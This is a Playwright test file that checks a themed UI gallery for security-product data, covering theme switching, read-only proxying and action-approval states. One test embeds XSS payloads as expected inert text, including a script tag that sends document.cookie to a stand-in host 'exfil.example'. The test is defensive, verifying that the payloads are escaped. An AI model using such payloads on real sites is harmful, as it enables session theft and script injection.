import { expect, test, type Page } from '@playwright/test';

/**
 * M2 demo moment: Facet's neutral elements, generated from Halvard's OpenAPI spec alone, render with
 * live data under two token sets that look clearly different, with no component code changed.
 */
const GALLERY = 'http://127.0.0.1:5173/gallery';
const RESOURCES = ['hosts', 'alerts', 'vulnerabilities', 'users'];

async function open(page: Page, tokens: 'facet' | 'halvard') {
  await page.setViewportSize({ width: 1440, height: 1000 });
  await page.goto(`${GALLERY}?tokens=${tokens}`);
  await expect(page.getByTestId('kpis')).toBeVisible();
  for (const r of RESOURCES) await expect(page.locator(`[data-facet-element="table"][data-resource="${r}"]`)).toBeVisible();
  // Charts render as SVG: wait until each has drawn.
  for (const id of ['chart-timeline', 'chart-heatmap', 'chart-graph']) await expect(page.getByTestId(id).locator('svg path').first()).toBeAttached();
  await page.waitForTimeout(500);
}

/** What the elements are made of, ignoring how they look. Must be equal under every token set. */
async function structure(page: Page) {
  return page.locator('[data-facet-element], [data-operation], th').evaluateAll((els) =>
    els.map((e) => [e.tagName, e.getAttribute('data-facet-element'), e.getAttribute('data-resource'), e.getAttribute('data-operation'), e.tagName === 'TH' ? e.textContent : null].join('|')),
  );
}

async function looks(page: Page) {
  return page.evaluate(() => {
    const cs = (el: Element | null) => (el === null ? undefined : getComputedStyle(el));
    const body = cs(document.body);
    const button = cs(document.querySelector('[data-operation="isolateHost"]'));
    const heading = cs(document.querySelector('h1'));
    return {
      background: body?.backgroundColor,
      text: body?.color,
      font: body?.fontFamily,
      fontSize: body?.fontSize,
      headingFont: heading?.fontFamily,
      radius: button?.borderTopLeftRadius,
      actionColor: button?.backgroundColor,
      scheme: document.documentElement.getAttribute('data-mantine-color-scheme'),
    };
  });
}

test('the same spec-generated elements look clearly different under two token sets', async ({ page }) => {
  await open(page, 'facet');
  const facetStructure = await structure(page);
  const facetLooks = await looks(page);
  const facetShot = await page.screenshot({ fullPage: true, path: 'docs/shots/m2-gallery-facet.png' });
  await page.locator('[data-resource="alerts"][data-facet-element="resource"]').screenshot({ path: 'docs/shots/m2-alerts-facet.png' });

  await open(page, 'halvard');
  const halvardStructure = await structure(page);
  const halvardLooks = await looks(page);
  const halvardShot = await page.screenshot({ fullPage: true, path: 'docs/shots/m2-gallery-halvard.png' });
  await page.locator('[data-resource="alerts"][data-facet-element="resource"]').screenshot({ path: 'docs/shots/m2-alerts-halvard.png' });

  // Same elements, same columns, same actions: only tokens changed.
  expect(facetStructure.length).toBeGreaterThan(40);
  expect(halvardStructure).toEqual(facetStructure);

  // Clearly different: every token-driven property changed.
  expect(facetLooks.scheme).toBe('light');
  expect(halvardLooks.scheme).toBe('dark');
  for (const key of ['background', 'text', 'font', 'fontSize', 'headingFont', 'radius', 'actionColor'] as const) {
    expect(halvardLooks[key], key).not.toBe(facetLooks[key]);
  }
  expect(facetLooks.radius).not.toBe('0px');
  expect(halvardLooks.radius).toBe('0px');

  // And in pixels: compare the top 1440×1000 of both pages.
  const changed = await page.evaluate(async ([a, b]) => {
    const load = async (b64: string) => createImageBitmap(await (await fetch(`data:image/png;base64,${b64}`)).blob());
    const [ia, ib] = await Promise.all([load(a), load(b)]);
    const w = Math.min(ia.width, ib.width, 1440);
    const h = Math.min(ia.height, ib.height, 1000);
    const read = (img: ImageBitmap) => {
      const c = new OffscreenCanvas(w, h);
      const ctx = c.getContext('2d');
      if (ctx === null) throw new Error('no 2d context');
      ctx.drawImage(img, 0, 0);
      return ctx.getImageData(0, 0, w, h).data;
    };
    const da = read(ia);
    const db = read(ib);
    let diff = 0;
    for (let i = 0; i < da.length; i += 4) {
      if (Math.abs((da[i] ?? 0) - (db[i] ?? 0)) + Math.abs((da[i + 1] ?? 0) - (db[i + 1] ?? 0)) + Math.abs((da[i + 2] ?? 0) - (db[i + 2] ?? 0)) > 48) diff += 1;
    }
    return diff / (w * h);
  }, [facetShot.toString('base64'), halvardShot.toString('base64')] as const);
  expect(changed).toBeGreaterThan(0.5);
});

test('the token switch re-themes in place, without reloading', async ({ page }) => {
  await open(page, 'facet');
  const before = await looks(page);
  await page.getByTestId('token-switch').getByText('Halvard brand').click();
  await expect(page).toHaveURL(/tokens=halvard/);
  await expect.poll(async () => (await looks(page)).background).not.toBe(before.background);
});

test('hostile API text renders as inert text', async ({ page }) => {
  const dialogs: string[] = [];
  page.on('dialog', (d) => { dialogs.push(d.message()); void d.dismiss(); });
  const outbound: string[] = [];
  page.on('request', (r) => { if (!r.url().startsWith('http://127.0.0.1:5173') && !r.url().startsWith('data:')) outbound.push(r.url()); });

  await open(page, 'halvard');
  const row = page.locator('[data-resource="alerts"] [data-row-id="alr_hostile01"]');
  await row.scrollIntoViewIfNeeded();
  await row.click();
  const detail = page.locator('[data-facet-element="detail"][data-resource="alerts"]');
  await expect(detail).toContainText('Web shell upload attempt <img src=x onerror=alert("halvard")>');
  await expect(detail).toContainText('<script>fetch("https://exfil.example/?c="+document.cookie)</script>');
  await detail.screenshot({ path: 'docs/shots/m2-hostile-alert.png' });

  expect(await page.locator('img[src="x"], [onerror]').count()).toBe(0);
  expect(await page.locator('[data-resource="alerts"] script').count()).toBe(0);
  expect(dialogs).toEqual([]);
  expect(outbound).toEqual([]);
});

test('every Halvard resource renders with its actions in their policy states, and nothing writes', async ({ page }) => {
  const writes: string[] = [];
  const authHeaders: string[] = [];
  page.on('request', (r) => {
    if (r.url().includes('/upstream/')) {
      if (r.method() !== 'GET') writes.push(`${r.method()} ${r.url()}`);
      const auth = r.headers().authorization;
      if (auth !== undefined) authHeaders.push(auth);
    }
  });
  await open(page, 'facet');
  for (const r of RESOURCES) {
    await expect(page.locator(`[data-facet-element="detail"][data-resource="${r}"]`)).toBeVisible();
    expect(await page.locator(`[data-resource="${r}"] tbody tr`).count(), r).toBeGreaterThan(0);
  }
  // Destructive → approval; non-destructive without a policy → blocked (deny by default).
  await expect(page.locator('[data-operation="isolateHost"]')).toHaveAttribute('data-state', 'approval');
  await expect(page.locator('[data-operation="revokeUserSessions"]')).toHaveAttribute('data-state', 'approval');
  await expect(page.locator('[data-operation="resolveAlert"]')).toHaveAttribute('data-state', 'block');
  await expect(page.locator('[data-operation="releaseHost"]')).toHaveAttribute('data-state', 'block');

  await page.locator('[data-operation="isolateHost"]').click();
  const dialog = page.getByRole('dialog');
  await expect(dialog).toBeVisible();
  await dialog.screenshot({ path: 'docs/shots/m2-approval-request.png' });
  await dialog.getByRole('button', { name: /request/i }).click();
  await expect(page.getByTestId('action-notice')).toContainText('not sent yet');

  expect(writes).toEqual([]);
  // The API key is added by the server-side proxy and never seen by the browser.
  expect(authHeaders).toEqual([]);
  expect(await page.content()).not.toContain('hv_demo_');
});

test('the preview proxy is read-only', async ({ request }) => {
  const res = await request.post('http://127.0.0.1:5173/upstream/halvard/hosts/hst_1/isolate', { data: { reason: 'test' } });
  expect(res.status()).toBe(405);
});
